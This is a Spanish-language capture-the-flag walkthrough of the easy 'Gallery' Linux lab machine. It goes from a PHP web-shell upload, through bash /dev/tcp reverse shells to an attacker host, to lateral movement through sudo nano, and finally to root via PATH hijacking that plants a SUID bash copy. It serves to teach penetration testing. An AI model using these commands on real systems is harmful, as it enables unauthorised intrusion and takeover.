# Máquina Gallery

#### OS: Linux
#### Tier: Facil
#### IP de ejemplo: 172.17.0.2

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 172.17.0.2
```
```
PORT   STATE SERVICE REASON
21/tcp open  ftp     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
```

puerto 21 (FTP) y 80, alojando una web. 

lancemos los scripts predeterminados de nmap para ver si el anonymous login está activo en FTP
```
❯ nmap -p21 -sCV 172.17.0.2

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
```
efectivamente, sin embargo nos conectamos y al listar archivos nos dice `550 Permission denied.`. Veamos la web

Al entrar vemos lo siguiente:

![imagen](assets/gallery-front.png)

un puñado de imágenes hechas con IA, realicemos fuzzing para encontrar rutas ocultas

![imagen](assets/gallery-fuzz.png)

solo vemos uno real: gallery. Entremos

![imagen](assets/gallery-dir.png)

entremos en uploads/

![imagen](assets/gallery-php.png)

handler.php parece interesante, pues en images solo vemos las imágenes del front page.Además de una carpeta ftp vacía

![imagen](assets/gallery-uploads.png)

parece un campo de subida de archivos muy simple, probemos a subir una shell en php

![imagen](assets/gallery-shell.png)

se ha subido exitosamente, accedamos desde el directory listing ( en /gallery)

![imagen](assets/gallery-img.png)

accedamos y usemos el parámetro cmd para ejecutar el comando id
```
http://172.17.0.2/gallery/uploads/images/shell.php?cmd=id
```

## Initial Infiltration

para establecer una reverse shell hagamos la típica por `/dev/tcp`, encodeando el `&` manualmente:

bash -c 'bash -i >%26 /dev/tcp/172.17.0.1/8443 0>%261'

establecemos un listener con `netcat` en el puerto 8443 y damos al enter en el navegador para iniciar la shell
```
❯ nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 172.17.0.2 36424
bash: cannot set terminal process group (24): Inappropriate ioctl for device
bash: no job control in this shell
www-data@f38d2f4908b0:/var/www/html/gallery/uploads/images$
```

y estabilizamos la shell

1. `script /dev/null -c bash` -> inicia una pseudo consola. Output esperado: Script started, output log file is '/dev/null'.
2. Pulsar Ctrl + z, esto deja la shell en el background y nos permite tratar la tty
3. tratar la tty desde nuestra shell, la que sale tras hacer el paso anterior: stty raw -echo;fg
4. escribimos `reset xterm` para resetear la terminal y obtener una xterm

## Lateral movement
vemos que en /home solo hay un usuario: `gallery`, a cuyo directorio no tenemos acceso. ENumeramos privilegios SUID y no parece haber ninguno fuera de lo común. Siguiendo con la enumeración sudo -l nos devuelve unas entradas interesantes:

```
User www-data may run the following commands on f38d2f4908b0:
    (gallery) NOPASSWD: /bin/nano
    (www-data) NOPASSWD: /bin/nano
```
al poder hacer nano como gallery podemos spawnear una shell como él. Hagámoslo.

vamos al directorio /tmp para que no haya problemas de permisos, y ejecutamos
```
sudo -u gallery nano test
```
usaremos `Ctrl + t` para ejecutar un comando, en este caso `id`
```
uid=1001(gallery) gid=1001(gallery) groups=1001(gallery)
```

por comodidad vamos a enviar una reverse shell a nuestro equipo, la 172.17.0.1, por un puerto distinto al inicial. En mi caso usaré el 443

```
bash -c 'bash -i >& /dev/tcp/172.17.0.1/443 0>&1' 
```
estabilizamos la shell siguiendo los mismos principios de antes.

## Privilege Escalation

ya como gallery, listemos sus privilegios a nivel de sudoers

```
gallery@f38d2f4908b0:/tmp$ sudo -l
...
User gallery may run the following commands on f38d2f4908b0:
    (ALL) NOPASSWD: /usr/local/bin/runme
```
al leer el archivo vemos mucho texto extraño

![imagen](assets/gallery-runme.png)

no tenemos el permiso de escribir sobre él
```
gallery@f38d2f4908b0:/tmp$ ls -la /usr/local/bin/runme
-rwxr----- 1 root gallery 16000 Mar 29  2025 /usr/local/bin/runme
```
así que ejecutémoslo
```
gallery@f38d2f4908b0:/tmp$ sudo /usr/local/bin/runme
Converting image...
sh: 1: convert: not found
Done.
```
parece que está llamando a convert de una forma relativa (convert) y no absoluta (/usr/bin/convert), esto suena a PATH Hijacking, técnica que tenéis explicada en detalle en [este](https://github.com/wh1t3w1s4/CTF-writeups/blob/main/HTB/Starting-Point/Tier%202/Oopsie.md) writeup

primero creemos un convert falso
```
cat > /tmp/convert <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
```
démosle permisos de ejecución
```
chmod +x /tmp/convert
```
y ejecutemos el binario usando como primera ruta del PATH el directorio /tmp

```
sudo PATH=/tmp:$PATH /usr/local/bin/runme
...
Converting image...
Done.
```
ahora si vemos los archivos en /tmp deberíamos ver rootbash, con el bit SUID.

![imagen](assets/gallery-bash.png)

ejecutamos /tmp/rootbash -p y nos convertimos a root

#### Resumen: file upload, sudo -l, PATH hijacking

